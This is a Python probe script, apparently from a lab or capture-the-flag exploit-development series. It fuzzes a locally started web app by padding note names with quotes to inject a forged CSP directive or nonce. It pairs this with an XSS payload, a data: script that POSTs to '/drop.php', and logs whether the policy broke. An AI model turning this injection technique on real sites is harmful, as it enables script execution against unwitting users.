#!/usr/bin/env python3
from __future__ import annotations

import collections
import importlib.util
import json
import re
import time
import urllib.parse
from pathlib import Path


ROOT = Path(__file__).resolve().parent
JSON_OUT = ROOT / "83_midspan_nonce_temporal_probe.json"
TEXT_OUT = ROOT / "83_midspan_nonce_temporal_probe.out"


def load(name: str, file: str):
    spec = importlib.util.spec_from_file_location(name, ROOT / file)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {file}")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


probe80 = load("probe80", "80_csp_header_lifecycle_probe.py")
probe81 = load("probe81", "81_csp_header_offset_summary.py")


DIRECTIVE = b"A; script-src-elem data:; x"
SHORT_NONCE = b"COD3XSS"


def cases() -> list[tuple[str, bytes]]:
    out: list[tuple[str, bytes]] = []
    for q in [32, 36, 40, 44, 48, 52]:
        out.append((f"q{q}_empty", b"'" * q))
        if q + len(DIRECTIVE) <= 520:
            out.append((f"q{q}_directive_tail", b"'" * q + DIRECTIVE))
        if q + len(SHORT_NONCE) <= 520:
            out.append((f"q{q}_shortnonce_tail", b"'" * q + SHORT_NONCE))
    return out


def event_rows(events: list[dict]) -> list[dict]:
    rows = []
    for e in events:
        text = e.get("text", "")
        block = e.get("block_parsed")
        if not block:
            continue
        if "nonce-" not in text and "Content-Security-Policy:" not in text:
            continue
        rows.append(
            {
                "seq": e["seq"],
                "pid": e["pid"],
                "kind": e["kind"],
                "block": e.get("block"),
                "block_delta": block["block_delta"],
                "ptr_delta": block["ptr_delta"],
                "file": e.get("file"),
                "text": text[:180],
            }
        )
    return rows


def main() -> int:
    probe80.probe72.ensure_dist_and_image()
    compile_info = probe80.compile_preload()
    start_info = probe80.start_stack()
    results = []
    try:
        for idx, (label, name) in enumerate(cases()):
            loc = probe80.create_note(name, b"", f"codex83-{idx}")
            offset = probe81.log_size()
            carry = "<script src=\"data:text/javascript,fetch('/drop.php',{method:'POST',body:'codex83'})\"></script>"
            status, headers, body = probe80.req(loc + "&" + urllib.parse.urlencode({"carry": carry}), timeout=6)
            time.sleep(0.1)
            raw = probe81.log_from(offset)
            log_path = probe80.WORK / f"83_midspan_{label}.log"
            log_path.write_text(raw)
            events = probe81.parse_events(raw)
            summary = probe81.summarize_events(events, name)
            rows = event_rows(events)
            write_end = summary["write_end_delta_est"]
            inspan_rows = [r for r in rows if 0 <= r["ptr_delta"] <= write_end or 0 <= r["block_delta"] <= write_end]
            csp = headers.get("Content-Security-Policy", "")
            results.append(
                {
                    "label": label,
                    "name_len": len(name),
                    "escaped_len": probe81.escaped_len(name),
                    "write_end": write_end,
                    "status": status,
                    "error": headers.get("X-Codex-Error"),
                    "body_len": len(body),
                    "normal_nonce": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", csp)),
                    "csp_has_directive": "script-src-elem data:" in csp,
                    "csp_has_short_nonce": "nonce-COD3XSS" in csp,
                    "log_path": str(log_path.relative_to(ROOT)),
                    "folio_allocs": summary["folio_allocs"],
                    "event_kinds": summary["event_kinds"],
                    "inspan_rows": inspan_rows,
                    "rows": rows[:30],
                }
            )
    finally:
        probe80.stop_stack()

    interesting = [
        r for r in results
        if r["status"] != 200 or not r["normal_nonce"] or r["csp_has_directive"] or r["csp_has_short_nonce"]
    ]
    out = {
        "compile": compile_info,
        "start": start_info,
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r["status"]) for r in results)),
        "interesting_count": len(interesting),
        "interesting": interesting,
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(out, indent=2, sort_keys=True))

    lines = [
        "# midspan nonce temporal probe",
        f"case_count={out['case_count']} status_counts={out['status_counts']} interesting_count={len(interesting)}",
    ]
    for r in results:
        lines.append(
            f"{r['label']}: status={r['status']} err={r['error']} normal_nonce={r['normal_nonce']} "
            f"directive={r['csp_has_directive']} short_nonce={r['csp_has_short_nonce']} "
            f"write_end={r['write_end']} folio={r['folio_allocs']} inspan_rows={r['inspan_rows'][:4]} log={r['log_path']}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
